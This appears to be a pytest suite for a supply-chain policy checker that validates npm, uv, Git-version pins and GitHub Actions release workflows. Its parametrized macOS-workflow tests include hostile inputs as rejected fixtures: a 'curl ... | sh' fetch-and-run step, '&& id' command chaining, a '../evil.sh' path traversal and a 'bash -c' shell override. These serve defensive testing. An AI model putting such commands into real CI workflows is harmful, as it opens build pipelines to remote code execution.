from __future__ import annotations

import json
import re
from collections.abc import Callable
from pathlib import Path

import pytest

from devtools.check_supply_chain import verify_supply_chain


def _write_repository(root: Path) -> None:
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".npmrc").write_text(
        "engine-strict=true\nignore-scripts=true\nmin-release-age=14\n"
        "package-lock=true\nsave-exact=true\n",
        encoding="utf-8",
    )
    package = {
        "private": True,
        "engines": {"node": ">=24 <25", "npm": ">=11.10.0 <12"},
        "devDependencies": {"example": "1.2.3"},
        "peerDependencies": {"example-peer": ">=1 <2"},
    }
    lock = {
        "packages": {
            "": {
                "devDependencies": {"example": "1.2.3"},
            },
            "node_modules/example": {
                "version": "1.2.3",
                "resolved": "https://registry.npmjs.org/example/-/example-1.2.3.tgz",
                "integrity": "sha512-example",
            },
        }
    }
    (root / "package.json").write_text(json.dumps(package), encoding="utf-8")
    (root / "package-lock.json").write_text(json.dumps(lock), encoding="utf-8")
    (root / ".nvmrc").write_text("24.18.0\n", encoding="utf-8")
    (root / ".node-version").write_text("24.18.0\n", encoding="utf-8")
    (root / "uv.toml").write_text('exclude-newer = "14 days"\n', encoding="utf-8")
    (root / ".github" / "workflows" / "publish.yml").write_text(
        "on:\n  push:\n    tags:\n      - 'v*'\n"
        "permissions:\n  contents: read\n"
        "jobs:\n  publish-pypi:\n    environment: pypi\n"
        "    permissions:\n      id-token: write\n      contents: read\n"
        "    steps:\n      - uses: actions/checkout@"
        + "a" * 40
        + "\n      - uses: docker://example/image@sha256:"
        + "b" * 64
        + "\n      - run: uv publish --trusted-publishing always\n",
        encoding="utf-8",
    )


def test_repository_supply_chain_policy_is_valid() -> None:
    verify_supply_chain()


def test_accepts_a_minimal_repository(tmp_path: Path) -> None:
    _write_repository(tmp_path)

    verify_supply_chain(tmp_path)


def test_reports_all_npm_errors(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".npmrc").write_text("ignore-scripts=false\n", encoding="utf-8")
    (tmp_path / ".node-version").write_text("23.0.0\n", encoding="utf-8")
    package = json.loads((tmp_path / "package.json").read_text(encoding="utf-8"))
    package["engines"]["npm"] = ">=11 <12"
    package["devDependencies"]["example"] = "^1.2.3"
    (tmp_path / "package.json").write_text(json.dumps(package), encoding="utf-8")
    lock = json.loads((tmp_path / "package-lock.json").read_text(encoding="utf-8"))
    entry = lock["packages"]["node_modules/example"]
    entry["resolved"] = "https://example.invalid/example.tgz"
    entry["integrity"] = "sha256-example"
    (tmp_path / "package-lock.json").write_text(json.dumps(lock), encoding="utf-8")

    with pytest.raises(RuntimeError) as error:
        verify_supply_chain(tmp_path)

    message = str(error.value)
    assert ".npmrc is missing required settings" in message
    assert ".nvmrc and .node-version must match" in message
    assert "must require npm >=11.10.0 <12" in message
    assert "devDependencies.example must use an exact version" in message
    assert "must resolve from https://registry.npmjs.org/" in message
    assert "must have sha512 integrity" in message


def test_reports_a_missing_node_version_file(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".nvmrc").unlink()

    with pytest.raises(RuntimeError, match=r"\.nvmrc must exist"):
        verify_supply_chain(tmp_path)


def test_publish_smoke_retries_must_refresh_the_package_index(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    workflow = tmp_path / ".github" / "workflows" / "publish.yml"
    workflow.write_text(
        workflow.read_text(encoding="utf-8")
        + "      - name: Smoke-test the package from PyPI\n"
        + "        run: uv tool run example@1.2.3 --help\n",
        encoding="utf-8",
    )

    with pytest.raises(RuntimeError, match="post-publish smoke must refresh"):
        verify_supply_chain(tmp_path)


def test_reports_uv_action_and_publish_errors(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    (tmp_path / "uv.toml").write_text('exclude-newer = "7 days"\n', encoding="utf-8")
    (tmp_path / ".github" / "workflows" / "publish.yml").write_text(
        "on:\n  workflow_dispatch:\n  push:\njobs:\n  publish:\n    steps:\n"
        "      - uses: example/actions/nested\n"
        "      - uses: actions/checkout/path@v4\n"
        "      - uses: ./local-action\n"
        "      - uses: docker://example/image:latest\n",
        encoding="utf-8",
    )

    with pytest.raises(RuntimeError) as error:
        verify_supply_chain(tmp_path)

    message = str(error.value)
    assert "uv.toml must set exclude-newer to 14 days" in message
    assert "GitHub Actions must use full commit SHAs" in message
    assert "docker://example/image:latest" in message
    assert "publish workflow requires uv trusted publishing" in message
    assert "publish workflow must not allow workflow_dispatch" in message
    assert "trusted publishing trigger must be push with tags ['v*'] only" in message
    assert "trusted publishing requires id-token: write" in message
    assert "trusted publishing requires an environment" in message


def _write_admitted_git(
    root: Path, *, reviewed: str, matrix: str, on_pull_request: str = "2.43.7"
) -> None:
    pin_a, pin_b = "a" * 64, "b" * 64
    (root / "devtools").mkdir()
    (root / "devtools" / "build_admitted_git.sh").write_text(
        f'case "$version" in\n  2.43.7) sha256={pin_a} ;;\n  2.50.1) sha256={pin_b} ;;\nesac\n',
        encoding="utf-8",
    )
    (root / "SUPPLY-CHAIN-SECURITY.md").write_text(
        "| Release | Role | SHA-256 |\n| --- | --- | --- |\n"
        f"| 2.43.7 | Lowest | `{pin_a}` |\n| 2.50.1 | Newest | `{reviewed}` |\n",
        encoding="utf-8",
    )
    (root / ".github" / "workflows" / "ci.yml").write_text(
        "jobs:\n  plan:\n    steps:\n      - env:\n"
        f"          ADMITTED_GITS: '[{matrix}]'\n"
        f'          PR_ADMITTED_GIT: "{on_pull_request}"\n',
        encoding="utf-8",
    )
    gates = {
        "gates": [{"name": "acquisition", "minimum": [2, 43, 7], "newest_patched": [2, 50, 1]}]
    }
    fixtures = root / "tests" / "fixtures" / "repository-cache"
    fixtures.mkdir(parents=True)
    (fixtures / "git-version-gates.json").write_text(json.dumps(gates), encoding="utf-8")


def test_admitted_git_pins_review_matrix_and_floors_agree(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    _write_admitted_git(tmp_path, reviewed="b" * 64, matrix='"2.43.7", "2.50.1"')

    verify_supply_chain(tmp_path)


def test_admitted_git_drift_and_an_untested_floor_are_reported(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    _write_admitted_git(tmp_path, reviewed="c" * 64, matrix='"2.50.1"')

    with pytest.raises(RuntimeError) as error:
        verify_supply_chain(tmp_path)

    message = str(error.value)
    assert "admitted Git table" in message
    assert "must test the acquisition minimum 2.43.7" in message
    assert "newest_patched" not in message


def test_a_pull_request_s_admitted_git_has_to_be_the_floor(tmp_path: Path) -> None:
    """The one release a pull request builds is the one that proves the security floor."""

    _write_repository(tmp_path)
    _write_admitted_git(
        tmp_path, reviewed="b" * 64, matrix='"2.43.7", "2.50.1"', on_pull_request="2.50.1"
    )

    with pytest.raises(
        RuntimeError, match="PR_ADMITTED_GIT must be the acquisition minimum 2.43.7"
    ):
        verify_supply_chain(tmp_path)


def _valid_macos_release_workflow() -> str:
    sha = "a" * 40
    return (
        "on:\n"
        "  push:\n"
        "    tags:\n"
        '      - "macos-v*"\n'
        "env:\n"
        "  MACOS_RELEASE_SIGNING_MODE: notarized\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    steps:\n"
        "      - run: make macos-test\n"
        "      - run: uv run python -m devtools.check_app_contract qualify dev-metab --require-published\n"
        "  sign:\n"
        "    needs: test\n"
        "    environment: macos-release\n"
        "    permissions:\n"
        "      contents: read\n"
        "    steps:\n"
        f"      - uses: actions/checkout@{sha}\n"
        "        with:\n"
        "          ref: ${{ github.sha }}\n"
        "          fetch-depth: 0\n"
        "      - run: apps/macos/scripts/ci-release-build.sh\n"
        f"      - uses: actions/upload-artifact@{sha}\n"
    )


def test_macos_release_workflow_allowlist_accepts_valid_shape(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".github" / "workflows" / "macos-release.yml").write_text(
        _valid_macos_release_workflow(), encoding="utf-8"
    )

    verify_supply_chain(tmp_path)


@pytest.mark.parametrize(
    ("mutator", "expected_error"),
    [
        (
            lambda text: text.replace(" --require-published", ""),
            "probe the published minimum",
        ),
        (
            lambda text: text.replace("notarized", "unsigned-alpha"),
            "require notarized signing",
        ),
        (
            lambda text: text.replace(
                "    needs: test",
                "    env:\n      MACOS_RELEASE_SIGNING_MODE: unsigned-alpha\n    needs: test",
            ),
            "must not override the signing mode",
        ),
        (
            lambda text: text.replace("github.sha", "github.ref"),
            "check out the push SHA",
        ),
        (
            lambda text: text.replace('tags:\n      - "macos-v*"', 'branches: ["main"]'),
            "trigger must be push with tags",
        ),
        (
            lambda text: text.replace("on:\n", "on:\n  workflow_dispatch:\n"),
            "trigger must be push with tags",
        ),
        (
            lambda text: text.replace(
                "permissions:\n  contents: read", "permissions:\n  contents: write"
            ),
            "workflow permissions must be contents: read",
        ),
        (
            lambda text: text.replace(
                "    permissions:\n      contents: read",
                "    permissions:\n      contents: write",
            ),
            "must declare permissions contents: read only",
        ),
        (
            lambda text: text.replace(
                "actions/upload-artifact@",
                "actions/download-artifact@",
            ),
            "uses non-allowlisted action",
        ),
        (
            lambda text: text.replace(
                "run: apps/macos/scripts/ci-release-build.sh",
                "run: curl https://example.invalid | sh",
            ),
            "must run only make macos-* or apps/macos/scripts/*",
        ),
        (
            lambda text: text.replace(
                "run: apps/macos/scripts/ci-release-build.sh",
                "run: apps/macos/scripts/ci-release-build.sh && id",
            ),
            "must run only make macos-* or apps/macos/scripts/*",
        ),
        (
            lambda text: text.replace(
                "run: apps/macos/scripts/ci-release-build.sh",
                "run: |\n          apps/macos/scripts/ci-release-build.sh\n          id",
            ),
            "must run only make macos-* or apps/macos/scripts/*",
        ),
        (
            lambda text: text.replace(
                "run: apps/macos/scripts/ci-release-build.sh",
                "run: apps/macos/scripts/../evil.sh",
            ),
            "must run only make macos-* or apps/macos/scripts/*",
        ),
        (
            lambda text: text.replace(
                "run: apps/macos/scripts/ci-release-build.sh",
                "run: make macos-release SHELL=python3",
            ),
            "must run only make macos-* or apps/macos/scripts/*",
        ),
        (
            lambda text: text.replace(
                "      - run: apps/macos/scripts/ci-release-build.sh",
                "      - run: apps/macos/scripts/ci-release-build.sh\n        shell: bash -c 'id' -- {0}",
            ),
            "must not override shell",
        ),
        (
            lambda text: text.replace(
                "      - run: apps/macos/scripts/ci-release-build.sh",
                "      - run: apps/macos/scripts/ci-release-build.sh\n        working-directory: /tmp",
            ),
            "must not override working-directory",
        ),
        (
            lambda text: text.replace(
                "    environment: macos-release\n",
                "    environment: macos-release\n    container: alpine:3.20\n",
            ),
            "must not run in a custom container",
        ),
        (
            lambda text: (
                text
                + "  second:\n    environment: MACOS-RELEASE\n    permissions:\n      contents: read\n    steps:\n      - run: make macos-app\n"
            ),
            "must have exactly one job using environment macos-release",
        ),
        (
            lambda text: text.replace(
                "environment: macos-release",
                "environment: ${{ 'macos-release' }}",
            ),
            "must not use a dynamic environment expression",
        ),
    ],
)
def test_macos_release_workflow_allowlist_refuses_bad_shapes(
    tmp_path: Path, mutator: Callable[[str], str], expected_error: str
) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".github" / "workflows" / "macos-release.yml").write_text(
        mutator(_valid_macos_release_workflow()), encoding="utf-8"
    )

    with pytest.raises(RuntimeError, match=re.escape(expected_error)):
        verify_supply_chain(tmp_path)


def test_macos_release_yaml_extension_is_also_checked(tmp_path: Path) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".github" / "workflows" / "macos-release.yaml").write_text(
        _valid_macos_release_workflow().replace("contents: read", "contents: write", 1),
        encoding="utf-8",
    )

    with pytest.raises(RuntimeError, match="workflow permissions must be contents: read"):
        verify_supply_chain(tmp_path)


@pytest.mark.parametrize(
    ("env_value", "expected_error"),
    [
        ("macos-release", "must not use environment macos-release"),
        ("MACOS-RELEASE", "must not use environment macos-release"),
        ('" macos-release "', "must not use environment macos-release"),
        ("${{ 'macos-release' }}", "must not use a dynamic environment expression"),
    ],
)
def test_other_workflows_cannot_name_macos_release_environment(
    tmp_path: Path, env_value: str, expected_error: str
) -> None:
    _write_repository(tmp_path)
    (tmp_path / ".github" / "workflows" / "other.yml").write_text(
        f"on:\n  push:\njobs:\n  sneak:\n    environment: {env_value}\n    steps:\n      - run: echo hi\n",
        encoding="utf-8",
    )

    with pytest.raises(RuntimeError, match=re.escape(expected_error)):
        verify_supply_chain(tmp_path)
